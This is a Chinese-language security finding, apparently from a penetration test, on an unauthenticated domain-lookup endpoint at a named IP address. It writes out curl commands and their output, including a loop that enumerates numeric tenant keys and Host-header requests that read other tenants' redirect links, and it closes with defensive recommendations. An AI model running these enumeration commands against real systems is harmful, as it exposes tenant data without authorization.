## 机制

后端维护一张「租户域名 → 跳转配置」的内存 map（精确字符串键，含数字键 1/222/2333，无通配/无 FQDN 归一化/大小写敏感）。/check 接口直接查这张表并回显布尔结果，无需任何认证。Host 路由与 /check 共用同一键集合：Host:<键> 命中即返回该租户跳转页（页面含 var urls=[跳转地址]）。

## 实测命令与回显

```bash
# 阳性（表内成员）
$ curl -s --interface en1 --noproxy '*' -H 'Host: c46qn.top' -w ' [%{http_code}]' "http://154.218.0.95:5000/check?domain=c46qn.top"
yes [200]
# 阴性（表外）
$ curl ... "http://154.218.0.95:5000/check?domain=google.com"
no [403]
# 缺参
$ curl ... "http://154.218.0.95:5000/check"
no domain [400]
# 数字键枚举（0-20000 全量）
$ for i in $(seq 0 20000); do r=$(curl -s ... ".../check?domain=$i"); [ "$r" = yes ] && echo HIT:$i; done
# → 1、222、2333
# 读其它租户跳转链接（跨租户信息泄露）
$ curl -s --interface en1 --noproxy '*' -H 'Host: 1' http://154.218.0.95:5000/
var urls = ["https://wx.mxzsdesign.com/app/register.php?site_id=156&topId=22082&sourceLink=1"]
$ curl -s -H 'Host: 222' http://154.218.0.95:5000/
var urls = ["https://notice.youxingvip.com"]
```

## 枚举价值

- 任意第三方可批量验证域名是否为该平台注册租户（客户规模侧写、定位同族站点）
- 数字键空间可穷举（0-20000 仅 3 键），配合 Host 路由可直接读出其它租户的注册跳转链接与 site_id/topId 业务参数
- 接口本身无反射、无 SQL 报错、无延时差 → 判为纯 map 查表，无注入面（SSRF 判定见 fact 1554 待续跑）

## 防御建议

/check 仅限内网/管理面调用，或加鉴权与全局限流；5000 备用监听不应与 80/443 同 vhost 共享业务路由。